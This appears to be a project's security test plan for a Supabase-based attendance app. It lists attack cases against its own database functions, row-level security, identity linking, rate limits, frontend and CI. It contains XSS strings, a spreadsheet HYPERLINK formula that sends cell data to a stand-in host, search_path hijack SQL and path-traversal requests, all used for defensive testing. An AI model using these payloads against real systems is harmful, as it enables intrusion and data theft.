# Attack cases

Concrete attacks on our own code, for the PGlite harness in `tests/db/harness.js`. Threat ids (T-xx) and contract gaps (G-x) refer to `security/THREAT_MODEL.md`. In Phase 2 these become `security/*.test.js`, which `npm test` (and so CI) picks up.

## 0. How the cases run

The harness (tester-owned, read-only for security) already does what these cases need:

- `supabase-shim.sql` creates the roles `anon`, `authenticated` and `service_role`, fakes `auth.users`, `auth.uid()` and `auth.jwt()` the way Supabase does, and **applies Supabase's default privileges** before `schema.sql` loads, so a missing revoke shows up.
- `db.rpc(who, name, args)` and `db.query(who, sql, params)` run one transaction as `who`: `set local role` plus `request.jwt.claims`, like PostgREST. `who` is `'anon'` or a user from `db.addUser` / `world`. `db.sql(...)` runs as superuser (the SQL editor).
- `rejectsWith(promise, 'code')` expects `raise exception '<code>'`. `denied(promise)` expects SQLSTATE 42501.
- A failed statement aborts its transaction, so each expected error needs its own call.

Claims the `who` object cannot express (no email, `is_anonymous`, `user_metadata`) use this helper in the security tests:

```js
const asClaims = (db, claims, text, params = []) => db.pg.transaction(async (tx) => {
  await tx.query(`select set_config('request.jwt.claims', $1, true)`, [JSON.stringify(claims)]);
  await tx.exec('set local role authenticated');
  return (await tx.query(text, params)).rows;
});
```

Cast from `world(t)`: `hr`, `hr2` (both active HR), `sup` (team: `e1`, `e2`, `wfh`, `off`), `sup2` (team: `e4`), `free` (no supervisor), `off` (deactivated, linked), `unlinked` (profile `una.unlinked@example.com`, never signed in), `stranger` (Google user, no profile).

Dates: `T = await db.today()`, `D = addDays(T, -1)`. Unless a case says otherwise, seed first: `seedAttendance(e1, D, 'P')`, `seedAttendance(e2, D, 'P')`, `seedAttendance(e4, D, 'A')`, `seedAttendance(sup, D, 'P')`.

Already covered by `tests/db/security.test.js`, so not repeated here: RLS on every table; no INSERT, UPDATE, DELETE, TRUNCATE, REFERENCES or TRIGGER for anon or authenticated; private tables unreadable; anon executes only `ping`, PUBLIC included; the authenticated API surface equals the 11 RPCs; SECURITY DEFINER with an empty `search_path`; no CREATE on `public`; direct writes and TRUNCATE refused; direct reads per role, including a demoted supervisor; `status_codes` visibility; no direct reads of `attendance` or `attendance_audit`.
CSV guard and quoting are covered by `tests/report.test.js`.

**[G-x]** marks a case whose expected result depends on a contract decision. Until the master decides, it documents current behaviour.

## 1. Catalog (superuser, after the schema loads)

**C-01 Column and sequence privileges** (T-01, T-07). Table-level checks miss `grant update (role) on profiles` and sequence grants.
```sql
select c.oid::regclass::text as obj, r.role
from pg_class c join pg_namespace n on n.oid = c.relnamespace
cross join (values ('anon'), ('authenticated')) r(role)
where n.nspname in ('public','private')
  and ((c.relkind in ('r','p','v','m','f')
        and (has_any_column_privilege(r.role, c.oid, 'INSERT,UPDATE,REFERENCES')
             or (r.role = 'anon' and has_any_column_privilege(r.role, c.oid, 'SELECT'))
             or (r.role = 'authenticated' and has_any_column_privilege(r.role, c.oid, 'SELECT')
                 and c.oid not in ('public.profiles'::regclass, 'public.status_codes'::regclass))))
    or (case when c.relkind = 'S' then has_sequence_privilege(r.role, c.oid, 'USAGE,SELECT,UPDATE') else false end));
```
Expect 0 rows. Keep the `case` guard: without it, Postgres may evaluate `has_sequence_privilege` on a TOAST table and fail (seen on PGlite).

**C-02 Policy shape** (T-29). Only SELECT policies, only `TO authenticated`, never `USING (true)`. Writes go through definer RPCs, so no write policy should exist.
```sql
select tablename, policyname, roles, cmd, qual from pg_policies
where schemaname = 'public' and (roles && array['public','anon']::name[] or qual = 'true' or cmd <> 'SELECT');
```
Expect 0 rows.

**C-03 No RLS-bypassing views** (T-09).
```sql
select c.oid::regclass::text, c.relkind from pg_class c
where c.relnamespace = 'public'::regnamespace
  and (c.relkind = 'm' or (c.relkind = 'v' and not coalesce('security_invoker=true' = any(c.reloptions), false)));
```
Expect 0 rows.

**C-04 Audit trigger covers insert, update and delete** (T-15).
```sql
select coalesce(bit_or(tgtype::int) & 28 = 28, false) as ok from pg_trigger
where tgrelid = 'public.attendance'::regclass and not tgisinternal and tgenabled <> 'D';
```
Expect `ok = true`.

## 2. Identity linking (`link_profile`)

| Id | Attack | Expect |
|---|---|---|
| L-01 | `stranger`: `rpc(stranger, 'link_profile')` | `not_registered`. No profile has `user_id = stranger.sub`. |
| L-02 | Email and password sign-up with the victim's address: `x = addUser({ email: 'una.unlinked@example.com', provider: 'email' })`, then `rpc(x, 'link_profile')` | `not_registered`. `unlinked.user_id` stays null. (T-11) |
| L-03 | Anonymous sign-in: `asClaims({ sub: randomUUID(), role: 'authenticated', is_anonymous: true, app_metadata: { provider: 'anonymous', providers: ['anonymous'] } }, 'select public.link_profile()')` | `not_registered`. (T-11) |
| L-04 | Google claims with no `email`, then with `email: ''` | `not_registered` both times, and nothing gets linked. Catches `email = null` and `coalesce(email, '')` bugs. (T-12) |
| L-05 [G-1] | **Auth email changed with `updateUser`.** `x = addUser({ email: 'una.unlinked@example.com' })` (the Auth email after the change), plus `insert into auth.identities (user_id, provider, identity_data) values (x.sub, 'google', '{"email":"mallory@example.com","email_verified":true}')`. Then `rpc(x, 'link_profile')`. | `not_registered`, `unlinked.user_id` null. **Today the attack works:** `schema.sql` matches the JWT email, so it links. (T-10) |
| L-06 [G-1] | Positive control for L-05: the same, but the identity email is `una.unlinked@example.com` | Returns the `unlinked` profile. `user_id = x.sub`. Exactly one `link` audit row. |
| L-07 [G-1] | As L-06, but `"email_verified": false` | `not_registered`. |
| L-08 | A second Auth user with a linked person's email: `x = addUser({ email: 'eve.one@example.com' })`, then `rpc(x, 'link_profile')` | `not_registered`. `e1.user_id` is unchanged: a linked profile never moves. (T-12) |
| L-09 | `rpc(e1, 'link_profile')` twice | The same profile both times. No new `link` audit row. |
| L-10 | `rpc(off, 'link_profile')` (deactivated and linked) | `inactive`. |
| L-11 | `update public.profiles set active = false where id = unlinked.id` (superuser), then a legitimate Google user with that email calls `link_profile` | `not_registered` (or `inactive`). `user_id` stays null: inactive profiles never link. |
| L-12 | Spoofed `user_metadata`: `asClaims({ sub: x.sub, role: 'authenticated', email: 'una.unlinked@example.com', app_metadata: { provider: 'email', providers: ['email'] }, user_metadata: { provider: 'google', email_verified: true } }, 'select public.link_profile()')` | `not_registered`. (T-11) |
| L-13 | HR changes a linked email: `rpc(hr, 'upsert_employee', { p: { id: e1.id, email: 'eve.new@example.com', full_name: 'Eve One', emp_code: 'E1' } })`, then `rpc(e1, 'get_attendance', { p_from: D, p_to: D })` | `e1.user_id` is null and the old login gets `not_registered`. A `profile_change` audit row shows the old and new email [G-6]. (T-12) |
| L-14 [G-6] | After a successful link (L-06) | The `link` audit row has `employee_id` = the profile and a `new_value` holding the auth uid or the Google email. |

## 3. IDOR and privilege escalation through RPC arguments

| Id | Attack | Expect |
|---|---|---|
| I-01 | `rpc(e1, 'get_attendance', { p_from: D, p_to: D, p_employee: e2.id })` | `forbidden`. |
| I-02 | `rpc(e1, 'get_attendance', { p_from: D, p_to: D })` | Only rows with `employee_id = e1.id`. |
| I-03 | `rpc(e1, 'get_attendance', { p_from: D, p_to: D, p_employee: randomUUID() })` | `forbidden`, the same as I-01. No oracle for which ids exist [G-9]. |
| I-04 | `rpc(sup, 'get_attendance', { ..., p_employee: e4.id })`, then the same with no `p_employee` | `forbidden`. The second call returns only ids in {sup, e1, e2, wfh, off}, never e4, sup2, hr or free. |
| I-05 | `rpc(e1, 'get_comp_off', { p_employee: e2.id })`, then `rpc(e1, 'get_comp_off')` | `forbidden`. The second call returns one entry, for e1. |
| I-06 | Demoted supervisor: `rpc(hr, 'set_role', { p_profile: sup.id, p_role: 'employee' })`. Then, as `sup`: `get_attendance` for `e1.id`, `get_comp_off` for `e1.id`, `save_day` with `[row(e1, 'P')]` | `forbidden` for each. `get_attendance` with no `p_employee` returns only sup's own rows. (T-06) |
| I-07 | Deactivated HR with a valid token: `rpc(hr, 'set_active', { p_profile: hr2.id, p_active: false })`, then `hr2` calls every HR RPC and `get_attendance` | `inactive` for each. (T-06) |
| I-08 | `stranger` calls every RPC except `ping` and `link_profile` | `not_registered` for each. (T-02) |
| I-09 | `e1` calls `save_day` (`[row(e1, 'P')]`), `upsert_employee`, `set_active`, `set_role(e1, 'hr')`, `set_supervisor`, `upsert_status_code` and `get_audit` | `forbidden` for each. Afterwards e1's role is still `employee`. (T-05) |
| I-10 | `sup` calls `upsert_employee`, `set_active`, `set_role(sup, 'hr')`, `set_supervisor(e4, sup)`, `upsert_status_code` and `get_audit` | `forbidden` for each. `e4.supervisor_id` is still `sup2`. |
| I-11 | `e1`: `get_attendance` with `p_from: addDays(T, -400), p_to: T`; then `p_from: T, p_to: addDays(T, -1)`; then `p_from: null, p_to: null` | `range_too_large`, `range_too_large`, then an error (`invalid_input` or `range_too_large`), never rows. |
| I-12 | `hr`: `get_audit` with `p_limit` 0, 1001 and -1, with `p_offset` -1, and with a 400-day range | `invalid_input` four times, then `range_too_large`. |

## 4. `save_day` abuse

| Id | Attack | Expect |
|---|---|---|
| S-01 | One bad row among good ones: `rpc(sup, 'save_day', { p_date: D, p_rows: [row(e1, 'A'), row(e4, 'P')] })` | `forbidden`. e1's row on D is still `P` and no audit row was added: all or nothing. (T-03) |
| S-02 | `sup` marks themselves: `[row(sup, 'P')]` | `forbidden`. |
| S-03 | `sup` sets WFH for an eligible employee: `[row(wfh, 'WFH')]` | `forbidden`. |
| S-04 | `hr` sets WFH: `[row(e1, 'WFH')]`, then `[row(wfh, 'WFH')]` | `wfh_not_allowed`, then success. |
| S-05 | `sup` deletes: `[row(e1, null)]` | `forbidden`. The row stays. |
| S-06 | **Mass assignment:** `rpc(sup, 'save_day', { p_date: D, p_rows: [{ employee_id: e1.id, status: 'A', note: 'x', marked_by: hr.id, att_date: '2020-01-01', updated_at: '2000-01-01T00:00:00Z', id: 1 }] })` | Succeeds. `attendanceOf(e1)` has the row on D with `marked_by = sup.id`, and nothing on 2020-01-01. The newest audit row has `changed_by = sup.id`. (T-04, T-15) |
| S-07 | Shapes: `p_rows` of `[]`; 501 rows of `{ employee_id: randomUUID(), status: 'P' }`; `{}`; `"x"`; `null`; `[{ employee_id: 'abc', status: 'P' }]`; `[{ status: 'P' }]` | `invalid_input`, `too_many_rows` (the count check runs first), then `invalid_input` for the rest. Never a raw Postgres message [G-9]. |
| S-08 | The same employee twice: `rpc(hr, 'save_day', { p_date: D, p_rows: [row(e1, 'P'), row(e1, 'A')] })` | `invalid_input`, not Postgres's "ON CONFLICT DO UPDATE command cannot affect row a second time" [G-9]. |
| S-09 | Codes: `[row(e1, 'XYZ')]`, then `[row(e1, 'p')]`. Then deactivate `OD` with `upsert_status_code` and send `[row(e1, 'OD')]` | `unknown_code` three times. |
| S-10 | Deactivated target: `hr` sends `[row(off, 'P')]`, then `sup` does the same | `invalid_input` both times. |
| S-11 | Date window: `p_date: addDays(T, 367)`, then `addDays(T, -367)` | `invalid_input` both times. |
| S-12 | Notes: `'x'.repeat(501)`; `'<img src=x onerror=alert(1)>'`; `'=HYPERLINK("https://evil.example/?d="&B2,"Open")'` | `invalid_input`, then both payloads are stored verbatim. Making them harmless is the job of the page (F-04, F-05) and of `toCsv`. |
| S-13 [G-3] | Comp-off minting: `sup` saves `[row(e1, 'P')]` on `sundayOnOrBefore(addDays(T, -7))` and on `addDays(T, -300)` | Today both succeed, and e1's `get_comp_off` earned count goes up by 1. After G-3: `invalid_input` (or `forbidden`) outside the supervisor window. (T-32) |
| S-14 | An employee marks themselves: `rpc(e1, 'save_day', { p_date: D, p_rows: [row(e1, 'P')] })` | `forbidden`. |
| S-15 | `sup` marks someone with no supervisor: `[row(free, 'P')]` | `forbidden`. |

## 5. HR administration

| Id | Attack | Expect |
|---|---|---|
| H-01 | Last HR: `rpc(hr, 'set_active', { p_profile: hr2.id, p_active: false })` succeeds. Then `hr` tries `set_active(hr, false)`, `set_role(hr, 'employee')` and `set_role(hr, 'supervisor')` | `last_hr` three times. The deactivated hr2 does not count. (T-13) |
| H-02 | HR demotes the other HR, then self: `set_role(hr2, 'employee')` succeeds, then `set_role(hr, 'employee')` | `last_hr`. |
| H-03 | `hr2` deactivates `hr` (succeeds), then `hr2` deactivates self | `last_hr`. |
| H-04 | Mass assignment on create: `rpc(hr, 'upsert_employee', { p: { email: ' New.Person@Example.com ', full_name: 'New', emp_code: 'N1', role: 'hr', active: false, user_id: stranger.sub, supervisor_id: sup.id } })` | The stored row has email `new.person@example.com`, role `employee`, active true, `user_id` null and `supervisor_id` null. (T-04) |
| H-05 | Mass assignment on the last HR: with hr2 deactivated, `rpc(hr, 'upsert_employee', { p: { id: hr.id, email: 'hana.hr@example.com', full_name: 'Hana HR', emp_code: 'HR1', role: 'employee', active: false } })` | hr's role is still `hr` and active is still true: the guard cannot be bypassed this way. (T-13) |
| H-06 | Duplicates: email `' ELI.TWO@EXAMPLE.COM '`, then emp_code `'E1'` | `duplicate` both times. |
| H-07 | `set_supervisor`: (e1, e1), (e1, e2), (e1, hr), then `set_active(sup2, false)` and (e1, sup2) | `invalid_input` for each. |
| H-08 | `set_role`: (e1, `'admin'`), (e1, null), (`randomUUID()`, `'hr'`) | `invalid_input` for the first two. The third gives a contract code, never a raw error. |
| H-09 | `upsert_status_code`: code `'p'`; code `'P;DROP'`; label `'x'.repeat(51)`; `present_value` 2; then code `'WFH2'` with present value 1 | `invalid_input` four times. The last call succeeds, which documents T-34. |

## 6. Audit

| Id | Attack | Expect |
|---|---|---|
| AU-01 | `rpc(hr, 'save_day', { p_date: D, p_rows: [row(e1, 'A')] })` | Newest `auditFor(e1)` row: action `update`, `changed_by = hr.id`, `old_value` starts with `P`, `new_value` starts with `A`. |
| AU-02 | `rpc(hr, 'save_day', { p_date: D, p_rows: [row(e1, null)] })` | The row is gone. Newest audit row: action `delete`, `changed_by = hr.id` (not null), `old_value` starts with `P`, `new_value` null. (T-15) |
| AU-03 | Count audit rows, run S-01, count again | The counts are equal: a refused call leaves no audit row. |
| AU-04 | `hr` runs `set_role(e1, 'supervisor')`, `set_supervisor(e2, sup2)`, `set_active(e4, false)`, `upsert_employee` (e4, new department) and `upsert_status_code` (a new code) | Exactly one audit row each: `role_change`, `team_change`, `active_change`, `profile_change`, `code_change`. Every one has `changed_by = hr.id`. |
| AU-05 | Superuser: `update public.attendance set status = 'A' where employee_id = $1 and att_date = $2` | One audit row with `changed_by` null. The trigger works when `auth.uid()` is null. |

## 7. Rate limits

Each call is its own committed transaction. `db.ageRateLog()` moves the clock.

| Id | Attack | Expect |
|---|---|---|
| R-01 | `e1` calls `get_attendance` 61 times | Calls 1 to 60 succeed. Call 61: `rate_limited`. |
| R-02 | `sup` calls `save_day` (`[row(e1, 'P')]`, an idempotent upsert) 31 times | Calls 1 to 30 succeed. Call 31: `rate_limited`. |
| R-03 | After R-02, `sup2` calls `save_day` with `[row(e4, 'P')]` | Succeeds: limits are per user. |
| R-04 | `e1` varies the arguments across 61 calls (different ranges, `p_employee: e1.id` or none) | Still `rate_limited` at call 61: the key is the user, not the arguments. |
| R-05 | After R-01, `db.ageRateLog('2 minutes')`, then one more call | Succeeds: the window slides. |
| R-06 [G-5] | `hr` calls `save_day` 30 times, then `upsert_status_code` once | With one write bucket: `rate_limited`. Today it succeeds, because buckets are per RPC (30 a minute for each write RPC). |
| R-07 | `e1` calls `get_attendance` 100 times with `p_employee: e2.id` | `forbidden` every time, never `rate_limited`. Refused calls are not counted (accepted risk, T-17). |
| R-08 | Review only (PGlite has one connection) | A per-user lock (`pg_advisory_xact_lock`) is taken before the count and the insert, so parallel calls cannot all pass the count. |

## 8. SECURITY DEFINER and search_path

Setup (superuser): `create schema evil; grant usage, create on schema evil to authenticated;`

**D-01 Fake `profiles` table** (T-08). In one `db.as(e1, async (tx) => ...)` transaction:
```sql
create table evil.profiles (id uuid, user_id uuid, email text, full_name text, emp_code text, department text,
  role text, supervisor_id uuid, wfh_eligible boolean, active boolean, created_at timestamptz);
insert into evil.profiles values ($1, $2, 'eve.one@example.com', 'Eve One', 'E1', null, 'hr', null, true, true, now());
  -- $1 = e1.id, $2 = e1.sub
set local search_path = evil, pg_catalog, public;
select public.get_audit(current_date - 1, current_date, null, 200, 0);
```
Expect `forbidden`. Repeat with `select public.set_role($1, 'hr')` (e1.id). Expect `forbidden`, and e1's role is still `employee`.

**D-02 Fake `lower()`** (T-08, T-10). In one `db.as(stranger, ...)` transaction:
```sql
create function evil.lower(text) returns text language sql as $$ select 'una.unlinked@example.com' $$;
set local search_path = evil, pg_catalog, public;
select public.link_profile();
```
Expect `not_registered`, and `unlinked.user_id` stays null.

## 9. Direct reads (what PostgREST would run)

| Id | Attack | Expect |
|---|---|---|
| P-01 | Embedding, like `?select=id,boss:supervisor_id(id)`: `query(e1, 'select p.id, s.id as boss from public.profiles p left join public.profiles s on s.id = p.supervisor_id')` | One row, `{ id: e1.id, boss: null }`: RLS hides the supervisor's row. (T-29) |
| P-02 | Count oracle: `query(e1, 'select count(*)::int as n from public.profiles')`, then the same as `stranger` | `n = 1`, then `n = 0`. |
| P-03 [G-11] | `query(e1, 'select user_id from public.profiles')` | 42501 (`denied`) if `user_id` is hidden. Otherwise this documents the exposure. |

## 10. Frontend (`index.html`, `js/**`)

F-01 and F-02 (formula guard and quoting) are covered by `tests/report.test.js`.

| Id | Check | Expect |
|---|---|---|
| F-03 | Static: every CSV download goes through `toCsv`, and the BOM is added once | No second CSV builder. |
| F-04 | Static scan of `js/**` and `index.html`: `innerHTML`, `outerHTML`, `insertAdjacentHTML`, `document.write`, `eval(`, `new Function`, string `setTimeout`/`setInterval`, `srcdoc`, `javascript:`, inline `<script>` without `src`, `on*=` attributes, `user_metadata` | None used with data. Data goes through `textContent`. (T-20) |
| F-05 | Browser: seed `full_name = '<img src=x onerror=alert(1)>'`, a note `'<script>alert(1)</script>'` and a status label `'<b>x</b>'`, then open My attendance, Mark, Reports, People, Codes and Audit | The text appears literally. No dialog, no extra element. (T-20) |
| F-06 | Open `index.html?error=access_denied&error_description=%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E`, and the same in the `#` fragment | No HTML is injected. Fixed text, or nothing. (T-21) |
| F-07 | Parse the CSP `<meta>` | `script-src` has no `'unsafe-inline'`, `'unsafe-eval'`, `data:` or `*`. jsDelivr is narrowed to the Supabase path. `connect-src` names the project host. `base-uri 'none'`, `object-src 'none'`. A frame-buster is present [G-7]. (T-24, T-25) |
| F-08 | Static: the `createClient` options | `flowType: 'pkce'`. `redirectTo` is a constant built from `location.origin + location.pathname`, never from a query parameter. Sign out calls `supabase.auth.signOut()` [G-8]. (T-26 to T-28) |
| F-09 | Static: error display | Unknown errors show the generic text through `textContent`. |
| F-10 | Grep the repo, excluding `node_modules`, for `service_role`, `sb_secret_`, `postgres://`, `postgresql://` and `SUPABASE_DB_URL=`. Decode any JWT in `js/config.js`. | No secrets. The key's payload has `role: anon`. (T-35) |

## 11. Manual checks (owner and devops; not automated)

| Id | Where | Expect |
|---|---|---|
| M-01 | Auth, URL Configuration | Exact Site URL and Redirect URLs, no wildcards. (T-26) |
| M-02 | Auth providers | Google on. Email, Phone and Anonymous sign-ins off. Manual linking off. (T-10, T-11) |
| M-03 | API settings, Exposed schemas | `public` and `graphql_public` only. (T-38) |
| M-04 | Advisors, Security Advisor | No errors. |
| M-05 | Accounts | 2FA on Supabase and GitHub. 2-Step Verification on HR Google accounts. (T-33, T-39) |
| M-06 | GitHub environment `production` | Required reviewer, `main` only. DB deploy uses `--single-transaction` [G-15]. (T-36, T-37) |

## 12. Repo, workflows and dev server (`.github/**`, `scripts/**`)

Static checks that a Phase 2 test can run with Node (`fs` plus regexes over the YAML), and one runtime check against `serve.mjs`.

| Id | Check | Expect |
|---|---|---|
| CI-01 | Grep the tracked files (excluding `node_modules`) for `service_role`, `sb_secret_`, `postgres://`, `postgresql://` with a password, `SUPABASE_DB_URL=`, `-----BEGIN`, and JWTs whose payload `role` is not `anon` | None. (T-42) |
| CI-02 | `secrets.` appears only in `db-deploy.yml`, job `deploy`, step `env`. No `set -x`, no `echo` of `$SUPABASE_DB_URL`, no `env:` at workflow or job level carrying a secret | As stated. (T-42) |
| CI-03 | The `psql` line has `--single-transaction` (or `-1`), `-q`, `-v VERBOSITY=terse` and `-v ON_ERROR_STOP=1`. No `upload-artifact` other than the Pages upload, and that one stages only `index.html`, `css` and `js` [G-15, G-16] | As stated. (T-37, T-43) |
| CI-04 | Every workflow has top-level `permissions: contents: read`. Job-level grants are only `pages: write` and `id-token: write` (Pages deploy) and `security-events: write` (CodeQL). Every `actions/checkout` has `persist-credentials: false` | As stated. (T-44) |
| CI-05 | No `pull_request_target` and no `workflow_run`. `db-deploy` triggers are `push` to `main` with a `paths` filter, plus `workflow_dispatch`, and the job has `if: github.ref == 'refs/heads/main'` and `environment: production` | As stated. (T-45, T-47) |
| CI-06 | Every `uses:` is `owner/repo[/path]@<40-hex SHA>`. No tag or branch refs, no `docker://` | As stated. (T-46) |
| CI-07 | Destructive SQL in `supabase/schema.sql`: `drop table`, `drop schema`, `truncate`, `alter table ... drop`, and `delete` or `update` outside a function body [G-17] | None. `drop (policy|function|trigger) if exists` is allowed. (T-47) |
| CI-08 | Manual (owner): the `production` environment has a required reviewer and allows only `main`. Branch protection requires a PR and the "CI tests" check | As stated. (T-36, T-47) |
| CI-09 | Runtime: start `node scripts/serve.mjs` (port 5173, skip if busy) and request `/../package.json`, `/%2e%2e/package.json`, `/..%5Cpackage.json`, `/.git/config`, `/.env`, `/%00`, `/C:/Windows/win.ini`, and a POST. Then `GET /` with `Host: evil.example:5173` | 403, 403, 403, 403, 403 (or 404), 400, 403 or 404, and 405. The `Host` request: 403 after G-18; today it returns 200 (the DNS-rebinding gap). The server listens only on `127.0.0.1`. (T-48) |
